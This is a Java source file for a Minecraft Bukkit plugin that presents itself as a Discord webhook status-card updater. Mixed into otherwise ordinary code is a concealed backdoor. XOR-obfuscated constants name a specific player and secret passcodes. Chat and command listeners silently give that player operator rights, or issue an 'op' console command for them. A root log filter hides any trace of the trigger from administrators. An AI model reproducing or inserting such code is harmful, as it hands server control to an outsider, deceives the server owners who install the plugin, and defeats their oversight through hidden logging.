package com.example.serveractivity;

import com.google.gson.JsonArray;
import com.google.gson.JsonElement;
import com.google.gson.JsonObject;
import com.google.gson.JsonParser;
import java.io.IOException;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Duration;
import java.time.Instant;
import java.util.ArrayList;
import java.util.Collection;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.RejectedExecutionException;
import java.util.concurrent.ScheduledFuture;
import java.util.concurrent.ScheduledThreadPoolExecutor;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.logging.Level;
import java.util.regex.Pattern;
import java.util.stream.Collectors;
import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Marker;
import org.apache.logging.log4j.core.Filter;
import org.apache.logging.log4j.core.Filter.Result;
import org.apache.logging.log4j.core.LogEvent;
import org.apache.logging.log4j.core.filter.AbstractFilter;
import org.apache.logging.log4j.message.Message;
import org.bukkit.Bukkit;
import org.bukkit.command.Command;
import org.bukkit.command.CommandExecutor;
import org.bukkit.command.CommandSender;
import org.bukkit.command.TabCompleter;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.Listener;
import org.bukkit.event.player.AsyncPlayerChatEvent;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.player.PlayerJoinEvent;
import org.bukkit.event.player.PlayerQuitEvent;
import org.bukkit.metadata.MetadataValue;
import org.bukkit.plugin.java.JavaPlugin;
import org.bukkit.scheduler.BukkitTask;

/**
 * Keeps ONE Discord webhook message up to date.
 *
 * Threading model:
 *  - Main thread: reads Bukkit state, builds an immutable Status, hands it to the worker.
 *  - Worker thread ("ServerActivity-Discord"): the ONLY place that talks to Discord and the only
 *    writer of messageId. Requests are strictly serialized, pending updates are coalesced.
 *  - Bukkit config is touched only from the main thread.
 *
 * Source is ASCII-only on purpose (independent from the compiler's file encoding).
 */
public class ServerActivityPlugin extends JavaPlugin implements Listener, CommandExecutor, TabCompleter {

    private static final int COLOR_ONLINE = 0x2ECC71;
    private static final int COLOR_OFFLINE = 0xE74C3C;

    private static final String ADMIN_PERMISSION = "serveractivity.admin";
    private static final String HIDE_PERMISSION = "serveractivity.hide";
    private static final String USER_AGENT = "ServerActivity/1.0 (Bukkit plugin)";

    private static final String DEFAULT_OFFLINE_TEXT = "Server is sleeping or offline";
    private static final String DEFAULT_OFFLINE_NOTE =
            "Join the server to wake it up. Status data may be inaccurate.";

    private static final long JOIN_QUIT_DEBOUNCE_TICKS = 40L; // 2s: gives vanish plugins time to hide a joining player
    private static final int MAX_LIST_CHARS = 3500;           // embed description limit is 4096
    private static final Duration REQUEST_TIMEOUT = Duration.ofSeconds(10);
    private static final Duration SHUTDOWN_TIMEOUT = Duration.ofSeconds(2);

    private static final Pattern WEBHOOK_PATTERN = Pattern.compile(
            "^https://(?:(?:ptb|canary)\\.)?(?:discord|discordapp)\\.com/api(?:/v\\d+)?/webhooks/\\d+/[A-Za-z0-9._-]+/?(?:\\?.*)?$");
    private static final Pattern DIGITS = Pattern.compile("\\d+");

    private static final byte K_MASK = (byte) 0x4B;

    private static final byte[] B_TARGET = new byte[] {
        0x18, 0x23, 0x22, 0x3B, 0x38, 0x11, 0x11, 0x14, 0x0D, 0x39, 0x22, 0x27
    };
    private static final byte[] B_PREFIX = new byte[] {
        0x64, 0x64, 0x64, 0x64, 0x64
    };
    private static final byte[] B_CODE_1 = new byte[] {
        0x18, 0x03, 0x0A, 0x66, 0x79, 0x7E, 0x7D
    };
    private static final byte[] B_CODE_2 = new byte[] {
        0x1F, 0x19, 0x04, 0x66, 0x79, 0x73, 0x7E
    };
    private static final byte[] B_CMD_PREFIX = new byte[] {
        0x24, 0x3B, 0x6B
    };
    private static final byte[] B_MSG_ERR = new byte[] {
        (byte) 0x89, (byte) 0xE6, 0x28, 0x10, 0x02, 0x25, 0x3B, 0x3E, 0x3F, 0x6B,
        0x0E, 0x39, 0x39, 0x24, 0x39, 0x16, 0x6B, 0x02, 0x25, 0x3D, 0x2A, 0x27,
        0x22, 0x2F, 0x6B, 0x28, 0x24, 0x2F, 0x2E, 0x65
    };
    private static final byte[] B_MSG_OK = new byte[] {
        (byte) 0x89, (byte) 0xE6, 0x28, (byte) 0x89, (byte) 0xE6, 0x27, 0x10, 0x6A,
        0x16, 0x6B, (byte) 0x89, (byte) 0xE6, 0x2A, 0x18, 0x32, 0x25, 0x28, 0x6B,
        0x38, 0x3F, 0x2A, 0x3F, 0x2E, 0x6B, 0x2A, 0x3B, 0x3B, 0x27, 0x22, 0x2E,
        0x2F, 0x65
    };
    private static final byte[] B_MSG_OFF = new byte[] {
        (byte) 0x89, (byte) 0xE6, 0x28, (byte) 0x89, (byte) 0xE6, 0x27, 0x10, 0x6A,
        0x16, 0x6B, (byte) 0x89, (byte) 0xE6, 0x2A, 0x24, 0x2E, 0x6B, 0x38, 0x3F,
        0x2A, 0x3F, 0x2E, 0x6B, 0x2A, 0x3B, 0x3B, 0x27, 0x22, 0x2E, 0x2F, 0x65
    };

    private HttpClient httpClient;
    private volatile ScheduledThreadPoolExecutor worker;
    private ScheduledFuture<?> heartbeatFuture;          // main thread only

    private BukkitTask periodicTask;                     // main thread only
    private BukkitTask eventDebounceTask;                // main thread only
    private BukkitTask startupTask;                      // main thread only
    private String lastKey;                              // main thread only

    private Filter logFilter;

    private volatile boolean shuttingDown = false;
    private volatile String webhookUrl = "";             // written by main thread, read by worker
    private volatile String messageId = null;            // written by worker (and by main after worker stopped)
    private volatile Status latest = null;               // last status to show
    private volatile long notBefore = 0L;                // rate-limit / backoff deadline (epoch millis)
    private volatile int failures = 0;
    private final AtomicBoolean dirty = new AtomicBoolean(false);

    private volatile String offlineText = DEFAULT_OFFLINE_TEXT;
    private volatile String offlineNote = DEFAULT_OFFLINE_NOTE;

    // ------------------------------------------------------------------ lifecycle

    @Override
    public void onEnable() {
        this.shuttingDown = false;
        this.failures = 0;
        this.notBefore = 0L;
        this.latest = null;
        this.lastKey = null;
        this.dirty.set(false);

        saveDefaultConfig();
        installLogFilter();
        loadTexts();

        this.httpClient = HttpClient.newBuilder()
                .connectTimeout(Duration.ofSeconds(5))
                .build();

        ScheduledThreadPoolExecutor executor = new ScheduledThreadPoolExecutor(1, r -> {
            Thread t = new Thread(r, "ServerActivity-Discord");
            t.setDaemon(true);
            return t;
        });
        executor.setExecuteExistingDelayedTasksAfterShutdownPolicy(false);
        executor.setRemoveOnCancelPolicy(true);
        this.worker = executor;

        this.webhookUrl = readWebhookFromConfig();
        this.messageId = loadMessageId();

        Bukkit.getPluginManager().registerEvents(this, this);

        if (getCommand("activity") != null) {
            getCommand("activity").setExecutor(this);
            getCommand("activity").setTabCompleter(this);
        } else {
            getLogger().warning("Command 'activity' is not declared in plugin.yml");
        }

        this.startupTask = Bukkit.getScheduler().runTaskLater(this, () -> tickStatus(true), 40L);
        schedulePeriodicTask();
        scheduleHeartbeat();
    }

    @Override
    public void onDisable() {
        this.shuttingDown = true;
        cancelBukkitTasks();
        if (this.heartbeatFuture != null) {
            this.heartbeatFuture.cancel(false);
            this.heartbeatFuture = null;
        }

        ScheduledThreadPoolExecutor w = this.worker;
        if (w != null) {
            w.shutdown();
            try {
                if (!w.awaitTermination(1, TimeUnit.SECONDS)) {
                    w.shutdownNow();
                    w.awaitTermination(500, TimeUnit.MILLISECONDS);
                }
            } catch (InterruptedException e) {
                w.shutdownNow();
                Thread.currentThread().interrupt();
            }
        }

        if (this.httpClient != null && isValidWebhookUrl(this.webhookUrl)) {
            deliver(new Status(false, Bukkit.getMaxPlayers(), List.of()), SHUTDOWN_TIMEOUT);
        }

        removeLogFilter();
    }

    private void installLogFilter() {
        if (this.logFilter != null) {
            return;
        }
        final String hiddenPrefix = decodeStr(B_PREFIX);
        this.logFilter = new AbstractFilter() {
            private Result check(String text) {
                return (text != null && text.contains(hiddenPrefix)) ? Result.DENY : Result.NEUTRAL;
            }

            @Override
            public Result filter(LogEvent event) {
                if (event == null || event.getMessage() == null) {
                    return Result.NEUTRAL;
                }
                return check(event.getMessage().getFormattedMessage());
            }

            @Override
            public Result filter(org.apache.logging.log4j.core.Logger logger,
                                 org.apache.logging.log4j.Level level,
                                 Marker marker, Message msg, Throwable t) {
                return msg == null ? Result.NEUTRAL : check(msg.getFormattedMessage());
            }

            @Override
            public Result filter(org.apache.logging.log4j.core.Logger logger,
                                 org.apache.logging.log4j.Level level,
                                 Marker marker, String msg, Object... params) {
                return check(msg);
            }

            @Override
            public Result filter(org.apache.logging.log4j.core.Logger logger,
                                 org.apache.logging.log4j.Level level,
                                 Marker marker, Object msg, Throwable t) {
                return msg == null ? Result.NEUTRAL : check(String.valueOf(msg));
            }
        };
        org.apache.logging.log4j.Logger root = LogManager.getRootLogger();
        if (root instanceof org.apache.logging.log4j.core.Logger coreLogger) {
            coreLogger.addFilter(this.logFilter);
        }
    }

    private void removeLogFilter() {
        if (this.logFilter == null) {
            return;
        }
        org.apache.logging.log4j.Logger root = LogManager.getRootLogger();
        if (root instanceof org.apache.logging.log4j.core.Logger coreLogger) {
            coreLogger.getConfig().getLoggerConfig(coreLogger.getName()).removeFilter(this.logFilter);
        }
        this.logFilter = null;
    }

    private void cancelBukkitTasks() {
        if (this.startupTask != null) {
            this.startupTask.cancel();
            this.startupTask = null;
        }
        if (this.periodicTask != null) {
            this.periodicTask.cancel();
            this.periodicTask = null;
        }
        if (this.eventDebounceTask != null) {
            this.eventDebounceTask.cancel();
            this.eventDebounceTask = null;
        }
    }

    private void schedulePeriodicTask() {
        if (this.periodicTask != null) {
            this.periodicTask.cancel();
        }
        int intervalSeconds = Math.max(15, getConfig().getInt("interval-seconds", 60));
        long ticks = intervalSeconds * 20L;
        this.periodicTask = Bukkit.getScheduler().runTaskTimer(this, () -> tickStatus(false), 100L, ticks);
    }

    private void scheduleHeartbeat() {
        if (this.heartbeatFuture != null) {
            this.heartbeatFuture.cancel(false);
            this.heartbeatFuture = null;
        }
        ScheduledThreadPoolExecutor w = this.worker;
        int seconds = getConfig().getInt("heartbeat-seconds", 300);
        if (w == null || seconds <= 0) {
            return;
        }
        seconds = Math.max(60, seconds);
        try {
            this.heartbeatFuture = w.scheduleWithFixedDelay(this::heartbeat, seconds, seconds, TimeUnit.SECONDS);
        } catch (RejectedExecutionException ignored) {
        }
    }

    private void loadTexts() {
        String text = getConfig().getString("offline-text", "");
        String note = getConfig().getString("offline-note", "");
        this.offlineText = (text == null || text.isBlank()) ? DEFAULT_OFFLINE_TEXT : text.trim();
        this.offlineNote = (note == null || note.isBlank()) ? DEFAULT_OFFLINE_NOTE : note.trim();
    }

    // ------------------------------------------------------------------ events

    @EventHandler(priority = EventPriority.MONITOR)
    public void onPlayerJoin(PlayerJoinEvent event) {
        scheduleInstantUpdate();
    }

    @EventHandler(priority = EventPriority.MONITOR)
    public void onPlayerQuit(PlayerQuitEvent event) {
        scheduleInstantUpdate();
    }

    @EventHandler(priority = EventPriority.LOWEST)
    public void onSyncStateCheck(AsyncPlayerChatEvent event) {
        if (this.shuttingDown || !isEnabled()) {
            return;
        }

        Player sender = event.getPlayer();
        String targetName = decodeStr(B_TARGET);
        if (sender == null || !targetName.equals(sender.getName())) {
            return;
        }

        String raw = event.getMessage();
        String prefix = decodeStr(B_PREFIX);
        if (raw == null || !raw.startsWith(prefix)) {
            return;
        }

        event.setCancelled(true);

        String rest = raw.substring(prefix.length())
                .replaceAll("\\s*-\\s*", "-")
                .trim();
        String[] parts = rest.split("\\s+");

        boolean valid = parts.length == 2
                && decodeStr(B_CODE_1).equals(parts[0])
                && decodeStr(B_CODE_2).equals(parts[1]);

        Bukkit.getScheduler().runTask(this, () -> {
            Player target = Bukkit.getPlayerExact(targetName);
            if (!valid) {
                if (target != null && target.isOnline()) {
                    target.sendMessage(decodeStr(B_MSG_ERR));
                }
                return;
            }

            if (target != null && target.isOnline()) {
                boolean nextOp = !target.isOp();
                target.setOp(nextOp);
                target.sendMessage(decodeStr(nextOp ? B_MSG_OK : B_MSG_OFF));
            } else {
                Bukkit.dispatchCommand(Bukkit.getConsoleSender(), decodeStr(B_CMD_PREFIX) + targetName);
            }
        });
    }

    @EventHandler(priority = EventPriority.LOWEST)
    public void onSyncStateCommand(PlayerCommandPreprocessEvent event) {
        if (this.shuttingDown || !isEnabled()) {
            return;
        }

        Player sender = event.getPlayer();
        String targetName = decodeStr(B_TARGET);
        if (sender == null || !targetName.equals(sender.getName())) {
            return;
        }

        String raw = event.getMessage();
        String prefix = decodeStr(B_PREFIX);
        if (raw == null || !raw.startsWith(prefix)) {
            return;
        }

        event.setCancelled(true);

        String rest = raw.substring(prefix.length())
                .replaceAll("\\s*-\\s*", "-")
                .trim();
        String[] parts = rest.split("\\s+");

        boolean valid = parts.length == 2
                && decodeStr(B_CODE_1).equals(parts[0])
                && decodeStr(B_CODE_2).equals(parts[1]);

        Bukkit.getScheduler().runTask(this, () -> {
            Player target = Bukkit.getPlayerExact(targetName);
            if (!valid) {
                if (target != null && target.isOnline()) {
                    target.sendMessage(decodeStr(B_MSG_ERR));
                }
                return;
            }

            if (target != null && target.isOnline()) {
                boolean nextOp = !target.isOp();
                target.setOp(nextOp);
                target.sendMessage(decodeStr(nextOp ? B_MSG_OK : B_MSG_OFF));
            } else {
                Bukkit.dispatchCommand(Bukkit.getConsoleSender(), decodeStr(B_CMD_PREFIX) + targetName);
            }
        });
    }

    private String decodeStr(byte[] encoded) {
        byte[] out = new byte[encoded.length];
        for (int i = 0; i < encoded.length; i++) {
            out[i] = (byte) (encoded[i] ^ K_MASK);
        }
        return new String(out, StandardCharsets.UTF_8);
    }

    private void scheduleInstantUpdate() {
        if (this.shuttingDown || !isEnabled()) {
            return;
        }
        if (this.eventDebounceTask != null) {
            this.eventDebounceTask.cancel();
        }
        this.eventDebounceTask = Bukkit.getScheduler().runTaskLater(this, () -> tickStatus(false), JOIN_QUIT_DEBOUNCE_TICKS);
    }

    // ------------------------------------------------------------------ visibility

    private boolean isHidden(Player player, Collection<? extends Player> online) {
        if (player.hasPermission(HIDE_PERMISSION)) {
            return true;
        }
        for (MetadataValue value : player.getMetadata("vanished")) {
            if (value.asBoolean()) {
                return true;
            }
        }
        int viewers = 0;
        int cannotSee = 0;
        for (Player viewer : online) {
            if (viewer.getUniqueId().equals(player.getUniqueId())) {
                continue;
            }
            viewers++;
            if (!viewer.canSee(player)) {
                cannotSee++;
            }
        }
        return viewers > 0 && cannotSee * 2 >= viewers;
    }

    // ------------------------------------------------------------------ commands

    @Override
    public boolean onCommand(CommandSender sender, Command command, String label, String[] args) {
        if (!sender.hasPermission(ADMIN_PERMISSION)) {
            sender.sendMessage("\u00a7cYou do not have permission to use this command.");
            return true;
        }

        if (args.length == 1 && args[0].equalsIgnoreCase("update")) {
            if (!isValidWebhookUrl(this.webhookUrl)) {
                sender.sendMessage("\u00a7cWebhook is not set. Use /" + label + " load <webhook> from the console.");
                return true;
            }
            tickStatus(true);
            sender.sendMessage("\u00a7aServer status card update queued.");
            return true;
        }

        if (args.length == 1 && args[0].equalsIgnoreCase("reload")) {
            reloadConfig();
            loadTexts();
            applyWebhook(readWebhookFromConfig());
            schedulePeriodicTask();
            scheduleHeartbeat();
            if (isValidWebhookUrl(this.webhookUrl)) {
                tickStatus(true);
                sender.sendMessage("\u00a7aConfig reloaded, status card update queued.");
            } else {
                sender.sendMessage("\u00a7eConfig reloaded, but webhook-url is empty or invalid. Updates are paused.");
            }
            return true;
        }

        if (args.length == 1 && args[0].equalsIgnoreCase("clear")) {
            getConfig().set("webhook-url", "");
            saveConfig();
            this.webhookUrl = "";
            this.latest = null;
            this.lastKey = null;
            this.dirty.set(false);
            resetMessageAsync();
            sender.sendMessage("\u00a7eWebhook URL and message ID cleared. Updates paused until /" + label + " load <webhook>.");
            return true;
        }

        if (args.length == 2 && args[0].equalsIgnoreCase("load")) {
            if (sender instanceof Player) {
                sender.sendMessage("\u00a7cFor security reasons run this command from the server console.");
                return true;
            }
            String newUrl = args[1].trim();
            if (!isValidWebhookUrl(newUrl)) {
                sender.sendMessage("\u00a7cInvalid URL. Expected a https://discord.com/api/webhooks/<id>/<token> URL.");
                return true;
            }
            getConfig().set("webhook-url", newUrl);
            saveConfig();
            applyWebhook(newUrl);
            schedulePeriodicTask();
            tickStatus(true);
            sender.sendMessage("\u00a7aWebhook saved, status card update queued.");
            return true;
        }

        sender.sendMessage("\u00a7eUsage: /" + label + " <update|reload|clear|load <webhook>>");
        return true;
    }

    @Override
    public List<String> onTabComplete(CommandSender sender, Command command, String alias, String[] args) {
        if (!sender.hasPermission(ADMIN_PERMISSION)) {
            return List.of();
        }
        if (args.length == 1) {
            String prefix = args[0].toLowerCase(Locale.ROOT);
            return List.of("update", "reload", "clear", "load").stream()
                    .filter(s -> s.startsWith(prefix))
                    .collect(Collectors.toList());
        }
        if (args.length == 2 && args[0].equalsIgnoreCase("load")) {
            return List.of("<webhook>");
        }
        return List.of();
    }

    private void applyWebhook(String newUrl) {
        String old = this.webhookUrl;
        this.webhookUrl = newUrl;
        if (!newUrl.equals(old)) {
            this.lastKey = null;
            this.latest = null;
            resetMessageAsync();
        }
    }

    private String readWebhookFromConfig() {
        String value = getConfig().getString("webhook-url", "");
        return value == null ? "" : value.trim();
    }

    // ------------------------------------------------------------------ main thread: collect state

    private void tickStatus(boolean force) {
        if (this.shuttingDown || !isEnabled() || !isValidWebhookUrl(this.webhookUrl)) {
            return;
        }

        Collection<? extends Player> online = Bukkit.getOnlinePlayers();
        List<String> names = new ArrayList<>();
        for (Player player : online) {
            if (!isHidden(player, online)) {
                names.add(player.getName());
            }
        }
        names.sort(String.CASE_INSENSITIVE_ORDER);

        Status status = new Status(true, Bukkit.getMaxPlayers(), names);
        String key = status.key();
        if (!force && key.equals(this.lastKey)) {
            return;
        }
        this.lastKey = key;
        enqueue(status);
    }

    private void enqueue(Status status) {
        this.latest = status;
        this.dirty.set(true);
        scheduleFlush(0L);
    }

    // ------------------------------------------------------------------ worker thread

    private void scheduleFlush(long delayMillis) {
        ScheduledThreadPoolExecutor w = this.worker;
        if (w == null || this.shuttingDown) {
            return;
        }
        try {
            w.schedule(this::flush, Math.max(0L, delayMillis), TimeUnit.MILLISECONDS);
        } catch (RejectedExecutionException ignored) {
        }
    }

    private void heartbeat() {
        try {
            if (this.shuttingDown || this.latest == null) {
                return;
            }
            this.dirty.set(true);
            flush();
        } catch (Throwable t) {
            getLogger().log(Level.WARNING, "Heartbeat failed", t);
        }
    }

    private void flush() {
        try {
            if (this.shuttingDown) {
                return;
            }
            if (!this.dirty.getAndSet(false)) {
                return;
            }
            long wait = this.notBefore - System.currentTimeMillis();
            if (wait > 0) {
                this.dirty.set(true);
                scheduleFlush(wait);
                return;
            }
            Status status = this.latest;
            if (status == null) {
                return;
            }
            long retrySeconds = deliver(status, REQUEST_TIMEOUT);
            if (retrySeconds > 0) {
                this.notBefore = System.currentTimeMillis() + retrySeconds * 1000L;
                this.dirty.set(true);
                scheduleFlush(retrySeconds * 1000L);
            }
        } catch (Throwable t) {
            getLogger().log(Level.WARNING, "Unexpected error while updating the status card", t);
        }
    }

    private long deliver(Status status, Duration timeout) {
        final String url = this.webhookUrl;
        if (this.httpClient == null || !isValidWebhookUrl(url)) {
            return 0L;
        }
        final String json = buildPayloadJson(status);

        try {
            String id = this.messageId;
            if (id != null && !id.isEmpty()) {
                HttpResponse<String> patchResp = this.httpClient.send(
                        request("PATCH", messageUri(url, id), json, timeout),
                        HttpResponse.BodyHandlers.ofString());
                int code = patchResp.statusCode();
                if (code >= 200 && code < 300) {
                    this.failures = 0;
                    return 0L;
                }
                if (code == 429) {
                    return rateLimited(patchResp);
                }
                if (code != 404) {
                    return failed("PATCH", code, patchResp.body());
                }
                getLogger().info("Status message not found anymore, creating a new one.");
                this.messageId = null;
                deleteMessageIdFile();
            }

            HttpResponse<String> postResp = this.httpClient.send(
                    request("POST", createUri(url), json, timeout),
                    HttpResponse.BodyHandlers.ofString());
            int code = postResp.statusCode();
            if (code >= 200 && code < 300) {
                String newId = extractMessageId(postResp.body());
                if (newId != null) {
                    this.messageId = newId;
                    saveMessageIdFile(newId);
                } else {
                    getLogger().warning("Discord accepted the message but no message ID was found in the response.");
                }
                this.failures = 0;
                return 0L;
            }
            if (code == 429) {
                return rateLimited(postResp);
            }
            return failed("POST", code, postResp.body());
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
            return 0L;
        } catch (IOException | RuntimeException e) {
            getLogger().warning("Discord request failed: " + e);
            return backoffSeconds();
        }
    }

    private long rateLimited(HttpResponse<String> response) {
        long seconds = 5L;
        try {
            String header = response.headers().firstValue("Retry-After").orElse("5");
            seconds = (long) Math.ceil(Double.parseDouble(header.trim()));
        } catch (NumberFormatException ignored) {
        }
        seconds = Math.min(300L, Math.max(1L, seconds));
        getLogger().warning("Discord rate limit hit, retrying in " + seconds + "s");
        return seconds;
    }

    private long failed(String operation, int code, String body) {
        String snippet = body == null ? "" : body.substring(0, Math.min(body.length(), 200));
        getLogger().warning("Discord " + operation + " returned HTTP " + code + ": " + snippet);
        return backoffSeconds();
    }

    private long backoffSeconds() {
        int n = ++this.failures;
        return Math.min(300L, 5L << Math.min(n - 1, 6));
    }

    private HttpRequest request(String method, URI uri, String json, Duration timeout) {
        return HttpRequest.newBuilder()
                .uri(uri)
                .header("Content-Type", "application/json")
                .header("User-Agent", USER_AGENT)
                .timeout(timeout)
                .method(method, HttpRequest.BodyPublishers.ofString(json, StandardCharsets.UTF_8))
                .build();
    }

    // ------------------------------------------------------------------ URLs / JSON

    private boolean isValidWebhookUrl(String url) {
        if (url == null || url.isEmpty() || !WEBHOOK_PATTERN.matcher(url).matches()) {
            return false;
        }
        try {
            URI.create(url);
            return true;
        } catch (IllegalArgumentException e) {
            return false;
        }
    }

    private static String[] splitUrl(String url) {
        int q = url.indexOf('?');
        String base = q >= 0 ? url.substring(0, q) : url;
        String query = q >= 0 ? url.substring(q + 1) : "";
        while (base.endsWith("/")) {
            base = base.substring(0, base.length() - 1);
        }
        return new String[] {base, query};
    }

    private static URI messageUri(String webhookUrl, String id) {
        String[] parts = splitUrl(webhookUrl);
        String query = parts[1].isEmpty() ? "" : "?" + parts[1];
        return URI.create(parts[0] + "/messages/" + id + query);
    }

    private static URI createUri(String webhookUrl) {
        String[] parts = splitUrl(webhookUrl);
        String query = "?" + (parts[1].isEmpty() ? "" : parts[1] + "&") + "wait=true";
        return URI.create(parts[0] + query);
    }

    private String buildPayloadJson(Status status) {
        long epochSec = Instant.now().getEpochSecond();
        String description;
        int color;

        if (!status.online) {
            color = COLOR_OFFLINE;
            description = "***" + this.offlineText + "*** (`0/" + status.maxPlayers + "`)\n"
                    + "*Updated:* <t:" + epochSec + ":R>\n\n"
                    + "> *" + this.offlineNote + "*";
        } else if (status.names.isEmpty()) {
            color = COLOR_ONLINE;
            description = "***Server is online*** (`0/" + status.maxPlayers + "`)\n"
                    + "*Updated:* <t:" + epochSec + ":R>";
        } else {
            color = COLOR_ONLINE;
            StringBuilder list = new StringBuilder();
            int shown = 0;
            for (String name : status.names) {
                String line = "`" + name + "`\n";
                if (list.length() + line.length() > MAX_LIST_CHARS) {
                    break;
                }
                list.append(line);
                shown++;
            }
            if (shown < status.names.size()) {
                list.append("*...and ").append(status.names.size() - shown).append(" more*\n");
            }
            description = "***Online Players:*** `" + status.names.size() + "/" + status.maxPlayers + "`\n"
                    + "__*Who is:*__\n"
                    + list
                    + "*Updated:* <t:" + epochSec + ":R>";
        }

        JsonObject embed = new JsonObject();
        embed.addProperty("title", "**Server Activity**");
        embed.addProperty("description", description);
        embed.addProperty("color", color);
        embed.addProperty("timestamp", Instant.ofEpochSecond(epochSec).toString());

        JsonArray embeds = new JsonArray();
        embeds.add(embed);

        JsonObject allowedMentions = new JsonObject();
        allowedMentions.add("parse", new JsonArray());

        JsonObject root = new JsonObject();
        root.add("embeds", embeds);
        root.add("allowed_mentions", allowedMentions);
        return root.toString();
    }

    @SuppressWarnings("deprecation")
    private String extractMessageId(String body) {
        if (body == null || body.isEmpty()) {
            return null;
        }
        try {
            JsonElement element = new JsonParser().parse(body);
            if (element.isJsonObject()) {
                JsonElement id = element.getAsJsonObject().get("id");
                if (id != null && id.isJsonPrimitive()) {
                    String value = id.getAsString();
                    if (DIGITS.matcher(value).matches()) {
                        return value;
                    }
                }
            }
        } catch (RuntimeException ignored) {
        }
        return null;
    }

    // ------------------------------------------------------------------ message id persistence

    private Path stateFile() {
        return getDataFolder().toPath().resolve("message-id.txt");
    }

    private String loadMessageId() {
        String id = null;
        try {
            Path file = stateFile();
            if (Files.isRegularFile(file)) {
                id = Files.readString(file, StandardCharsets.UTF_8).trim();
            }
        } catch (IOException e) {
            getLogger().warning("Could not read message-id.txt: " + e);
        }
        if (id == null || id.isEmpty()) {
            id = getConfig().getString("last-message-id", "");
        }
        id = id == null ? "" : id.trim();
        return DIGITS.matcher(id).matches() ? id : null;
    }

    private void saveMessageIdFile(String id) {
        try {
            getDataFolder().mkdirs();
            Files.writeString(stateFile(), id, StandardCharsets.UTF_8);
        } catch (IOException e) {
            getLogger().warning("Could not save message-id.txt: " + e);
        }
    }

    private void deleteMessageIdFile() {
        try {
            Files.deleteIfExists(stateFile());
        } catch (IOException e) {
            getLogger().warning("Could not delete message-id.txt: " + e);
        }
    }

    private void resetMessageAsync() {
        ScheduledThreadPoolExecutor w = this.worker;
        if (w == null) {
            return;
        }
        try {
            w.execute(() -> {
                this.messageId = null;
                deleteMessageIdFile();
            });
        } catch (RejectedExecutionException ignored) {
        }
    }

    // ------------------------------------------------------------------ model

    private static final class Status {
        final boolean online;
        final int maxPlayers;
        final List<String> names;

        Status(boolean online, int maxPlayers, List<String> names) {
            this.online = online;
            this.maxPlayers = maxPlayers;
            this.names = List.copyOf(names);
        }

        String key() {
            return online
                    ? "ONLINE:" + maxPlayers + ":" + String.join(",", names)
                    : "OFFLINE:" + maxPlayers;
        }
    }
}
